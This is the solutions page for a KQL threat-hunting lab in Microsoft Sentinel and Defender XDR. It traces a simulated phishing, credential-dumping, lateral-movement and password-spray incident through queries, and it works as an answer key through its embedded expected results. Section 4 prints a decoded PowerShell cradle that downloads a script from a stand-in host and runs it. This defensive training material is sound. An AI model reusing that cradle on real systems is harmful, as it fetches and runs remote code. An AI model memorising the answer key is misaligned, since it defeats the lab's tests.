# Solutions · 04 KQL in Microsoft Sentinel and Defender XDR

Run these in http://localhost:5000/kql or with `.\lab kql "..."`. Times are UTC on the scenario day.

## 1. Schema first
```kql
DeviceProcessEvents
| getschema
| project ColumnName, ColumnType
```
<!-- expect: InitiatingProcessFileName; InitiatingProcessCommandLine; ProcessVersionInfoOriginalFileName -->

- The process itself: `FileName`, `FolderPath`, `ProcessCommandLine`, `SHA256`, `AccountName`.
- The parent: every `InitiatingProcess*` column (`InitiatingProcessFileName`, `...FolderPath`,
  `...CommandLine`, `...Id`); the grandparent: `InitiatingProcessParentFileName`.
- PE metadata: `ProcessVersionInfoOriginalFileName`, `...CompanyName`, `...ProductName`,
  `...FileDescription`. A file whose name on disk differs from its `OriginalFileName` has been renamed.

`getschema` works on any table or query - use it whenever you are unsure of a column name.

## 2. What Defender already told us
```kql
AlertInfo
| join kind=inner (AlertEvidence
    | where EntityType in ("Machine", "User")
    | project AlertId, EntityType, DeviceName, AccountName) on AlertId
| summarize Devices = make_set_if(DeviceName, isnotempty(DeviceName)),
            Accounts = make_set_if(AccountName, isnotempty(AccountName))
    by Timestamp, Title, Severity, Category
| order by Timestamp asc
```
<!-- expect: Possible credential dumping via comsvcs.dll; Suspicious service installation (PsExec); Event log was cleared; CouponFinder -->

| Time | Alert | Severity | Device / account |
|---|---|---|---|
| 09:31:50 | Suspicious PowerShell command line | Medium | ws-fin-07 / j.harlow |
| 10:11:45 | Attempt to turn off Microsoft Defender Antivirus protection | Medium | ws-fin-07 / j.harlow |
| 10:15:12 | Possible credential dumping via comsvcs.dll | **High** | ws-fin-07 / j.harlow |
| 10:38:32 | Suspicious service installation (PsExec) | Medium | srv-file-01 / m.reyes |
| 11:55:55 | Event log was cleared | Medium | srv-file-01 / system |
| 14:02:11 | PUA: Bundled software detected (CouponFinder) | Low | ws-sales-11 / t.brennan |

The CouponFinder PUA on ws-sales-11 is unrelated noise (bundleware, a separate low-priority ticket). The
other five tell one story across two hosts. Defender raised them hours before anyone looked - triage speed
matters more than having alerts. (The `Category` values use Defender's older names such as
`DefenseEvasion`; ATT&CK v18+ calls these tactics Stealth / Defense Impairment.)

## 3. Initial access in Defender data
```kql
let day = startofday(toscalar(DeviceProcessEvents | summarize min(Timestamp)));
DeviceProcessEvents
| where DeviceName == "ws-fin-07.meridian.local"
| where Timestamp between (day + 9h + 31m .. day + 9h + 33m)
| project Timestamp, InitiatingProcessFileName, FileName, ProcessCommandLine, AccountName
| order by Timestamp asc
```
<!-- expect: OUTLOOK.EXE; EXCEL.EXE; Q4_Payroll_Adjustment.xlsm; schtasks.exe; msteamsupd.exe -->

`OUTLOOK.EXE > EXCEL.EXE (Q4_Payroll_Adjustment.xlsm) > cmd.exe > powershell.exe (-nop -w hidden -enc)
> schtasks.exe` and `powershell.exe > msteamsupd.exe` - the same chain you built from Sysmon in module 03.

## 4. Decode inside KQL
```kql
DeviceProcessEvents
| where FileName =~ "powershell.exe" and ProcessCommandLine has " -enc "
| extend Encoded = extract(@"-enc\s+([A-Za-z0-9+/=]+)", 1, ProcessCommandLine)
| extend Bytes = base64_decode_toarray(Encoded)
| mv-apply b = Bytes to typeof(int) on (where b != 0 | summarize Chars = make_list(b))
| project Timestamp, DeviceName, Decoded = make_string(Chars)
```
<!-- expect: DownloadString; files.dropzone-share.test/a.ps1 -->

PowerShell's `-EncodedCommand` is base64 of **UTF-16LE** text, so every ASCII character is followed by a
`0x00` byte. `base64_decode_tostring()` assumes UTF-8 and returns `I\0E\0X\0...`. Decoding to bytes,
dropping the zeros (fine for ASCII text) and rebuilding the string gives
`IEX (New-Object Net.WebClient).DownloadString('http://files.dropzone-share.test/a.ps1')`.

## 5. Threat intel join
```kql
ThreatIntelligenceIndicator
| where Active and isnotempty(DomainName)
| join kind=inner (DeviceNetworkEvents | where isnotempty(RemoteUrl)) on $left.DomainName == $right.RemoteUrl
| summarize Connections = count(), FirstSeen = min(Timestamp), LastSeen = max(Timestamp)
    by DomainName, DeviceName, InitiatingProcessFileName, ThreatType
```
<!-- expect: sync.cloudmetrics-api.test; 867; files.dropzone-share.test; QuillBeacon C2 -->

```kql
DeviceFileEvents
| where SHA256 == "88a8cccf1402de2accc7ff68c028b073e5d2357421d20f83a95ce9c17a372987"
| project Timestamp, DeviceName, FolderPath, InitiatingProcessFileName
```
<!-- expect: ws-fin-07.meridian.local; msteamsupd.exe; powershell.exe -->

- `files.dropzone-share.test` (QuillBeacon stager): powershell.exe on ws-fin-07, 2 connections at 09:31:43-46.
- `sync.cloudmetrics-api.test` (QuillBeacon C2): msteamsupd.exe on ws-fin-07, 867 connections from 09:32:05
  to 23:58.
- The implant hash was written once, by powershell.exe on ws-fin-07 at 09:31:47. Only one device: the
  malware did not spread by file copy.

## 6. Scope the phishing email
```kql
EmailAttachmentInfo
| where FileName endswith ".xlsm"
| join kind=inner (EmailEvents
    | project NetworkMessageId, RecipientEmailAddress, DeliveryAction, DeliveryLocation, Subject) on NetworkMessageId, RecipientEmailAddress
| project Timestamp, SenderFromAddress, RecipientEmailAddress, DeliveryAction, DeliveryLocation, FileName, SHA256
```
<!-- expect: j.harlow@meridianfreight.com; s.ibrahim@meridianfreight.com; Junked; l.moreau@meridianfreight.com -->

```kql
DeviceProcessEvents
| where FileName =~ "EXCEL.EXE" and ProcessCommandLine has "Q4_Payroll_Adjustment.xlsm"
| project Timestamp, DeviceName, AccountName
```
<!-- expect: ws-fin-07.meridian.local; j.harlow -->

Five recipients; four `Delivered` to the inbox (j.harlow, p.nakamura, d.whitfield, s.ibrahim) and one
`Junked` (l.moreau). Opened only on **ws-fin-07 by j.harlow** at 09:31:22. Response: purge the message
from all five mailboxes (it shares one `NetworkMessageId`), warn the other three users, block the sender
domain `meridian-freight-hr.test`.

## 7. Same event, two sources
```kql
DeviceEvents
| where ActionType == "OpenProcessApiCall" and FileName =~ "lsass.exe"
| project Timestamp, DeviceName, InitiatingProcessFileName, InitiatingProcessCommandLine, AdditionalFields
```
<!-- expect: rundll32.exe; comsvcs.dll; 2097151 -->

```kql
Sysmon
| where EventID == 10 and TargetImage endswith "lsass.exe"
| project TimeGenerated, Computer, SourceImage, TargetImage, GrantedAccess, CallTrace
```
<!-- expect: rundll32.exe; 0x1FFFFF; comsvcs.dll -->

Both show rundll32 opening LSASS at 10:15:03 on ws-fin-07. Defender stores the access mask as a decimal
number in `AdditionalFields.DesiredAccess` (2097151 = 0x1FFFFF, PROCESS_ALL_ACCESS) and gives you the full
command line of the initiating process. Sysmon gives the hex `GrantedAccess` and the `CallTrace` - the DLLs on
the stack, here including `comsvcs.dll`, which is the fingerprint of the MiniDump technique.

## 8. Lateral movement and high-value assets
```kql
let hva = _GetWatchlist('HighValueAssets') | project Hostname = tolower(Hostname), Criticality;
DeviceLogonEvents
| where ActionType == "LogonSuccess" and Protocol == "NTLM"
| extend Hostname = tolower(tostring(split(DeviceName, ".")[0]))
| join kind=inner hva on Hostname
| project Timestamp, DeviceName, Criticality, AccountName, RemoteIP, RemoteDeviceName
```
<!-- expect: srv-file-01.meridian.local; m.reyes; dc01.meridian.local; svc_bkp; critical -->

```kql
let privileged = _GetWatchlist('Identities') | where Privileged == true | project SamAccountName;
DeviceLogonEvents
| where AccountName in (privileged) and LogonType == "RemoteInteractive"
| project Timestamp, DeviceName, AccountName, RemoteDeviceName
```
<!-- expect: m.reyes; ws-fin-07.meridian.local; WS-IT-01 -->

- 10:38:12 m.reyes -> srv-file-01 (high) from WS-FIN-07, NTLM: an admin account used **from a finance
  workstation** - the PsExec lateral movement.
- 13:15:02 `svc_bkp` -> dc01 (**critical**) from WS-FIN-07: an account that did not exist at the start
  of the day logging on to the domain controller.
- 08:47:05 the privileged m.reyes RDP'd into ws-fin-07 - this left domain admin credentials in the
  workstation's LSASS for the attacker to steal. A tiering problem: admin accounts should never log on
  interactively to user workstations.

Watchlists turn "a logon" into "a logon to something we care about".

## 9. The second incident: password spray
```kql
SigninLogs
| where ResultType == "50126"
| summarize Users = dcount(UserPrincipalName), Attempts = count(), First = min(TimeGenerated), Last = max(TimeGenerated)
    by IPAddress, Country = tostring(LocationDetails.countryOrRegion)
| where Users > 10
```
<!-- expect: 198.51.100.77; NL; 36 -->

```kql
SigninLogs
| where IPAddress == "198.51.100.77"
| summarize count() by ResultType, ResultDescription
```
<!-- expect: 50126; 50034; 0 -->

**198.51.100.77** (Netherlands) tried 40 accounts between 05:00:03 and ~05:05: 36 wrong passwords
(**50126**), 3 accounts that do not exist (**50034** - the attacker's username list is partly guessed), and
**1 success (0)**. One attempt per account a few seconds apart is the spray pattern: it stays under per-user
lockout thresholds.

## 10. Did the spray work?
```kql
let sprayers = SigninLogs
    | where ResultType == "50126"
    | summarize Accounts = dcount(UserPrincipalName) by IPAddress
    | where Accounts >= 10;
SigninLogs
| where ResultType == "0"
| join kind=inner sprayers on IPAddress
| project TimeGenerated, UserPrincipalName, IPAddress, Accounts, ClientAppUsed, AuthenticationRequirement, UserAgent
```
<!-- expect: a.okafor@meridianfreight.com; Authenticated SMTP; singleFactorAuthentication; BAV2ROPC -->

**a.okafor@meridianfreight.com** signed in at 05:02:13 from the spraying IP through **Authenticated SMTP**,
`AuthenticationRequirement = singleFactorAuthentication`, user agent `BAV2ROPC` (the legacy
"basic auth to OAuth" client). Legacy protocols (SMTP AUTH, IMAP, POP) cannot do an MFA prompt, so a correct
password is enough. Her other sign-ins that day come from London (GB) and some use MFA - an attacker in the NL
at 05:00 and her at 09:45 in the office is also "impossible travel". Response: disable the account / revoke
sessions, reset the password, and **block legacy authentication** with Conditional Access. This rule is
saved as `detections/sentinel/spray_success_legacy_auth.yaml`.

## 11. Beacons in Defender data
```kql
DeviceNetworkEvents
| where InitiatingProcessFileName in~ ("msteamsupd.exe", "ms-teams.exe") and RemoteIPType == "Public"
| order by DeviceName asc, InitiatingProcessFileName asc, Timestamp asc
| extend Delta = iff(prev(DeviceName) == DeviceName and prev(InitiatingProcessFileName) == InitiatingProcessFileName,
                     datetime_diff('second', Timestamp, prev(Timestamp)), long(null))
| summarize Connections = count(), AvgSec = round(avg(Delta), 1), StdevSec = round(stdev(Delta), 1)
    by DeviceName, InitiatingProcessFileName, RemoteUrl
| order by Connections desc
```
<!-- expect: msteamsupd.exe; sync.cloudmetrics-api.test; presence.teams.microsoft.com; ms-teams.exe -->

`msteamsupd.exe` beacons every ~60 s (stdev ~4 s) from one device; `ms-teams.exe` every ~300 s (stdev ~5 s)
from all six workstations. Teams is benign because:
1. it runs on **every** workstation (high prevalence), the C2 on exactly one;
2. the destination `presence.teams.microsoft.com` is a known Microsoft service, the other is a TI hit on a
   `.test` domain nobody else uses;
3. the process is the real Teams client from `C:\Program Files\WindowsApps\MSTeams_...`, not a binary in
   `AppData\Roaming` written by PowerShell 10 minutes after a macro.

`prev()` only works on a sorted (serialized) result - hence the `order by` before it.

## 12. Why more rows?
```kql
print SysmonNetwork = toscalar(Sysmon | where EventID == 3 | count),
      DefenderNetwork = toscalar(DeviceNetworkEvents | count)
```
<!-- expect: 946; 2171 -->

```kql
DeviceNetworkEvents
| summarize Connections = count() by InitiatingProcessFileName
| order by Connections desc
| take 6
```
<!-- expect: ms-teams.exe; OUTLOOK.EXE; msteamsupd.exe -->

Sysmon logs only what its configuration keeps (the lab's config drops most browser, Teams and Outlook
traffic to stay quiet), while Defender records every connection a process makes. The 692 Teams and 333
Outlook connections are the difference. When you port a detection: a rule written for Defender data can
fire on benign traffic Sysmon never saw (more false positives), and a rule written for Sysmon can miss
activity Defender sees (or vice versa if a Sysmon rule depends on a field Defender lacks). Always re-test a
ported rule against the target data - that is what the lab's tests do for every Sigma rule.
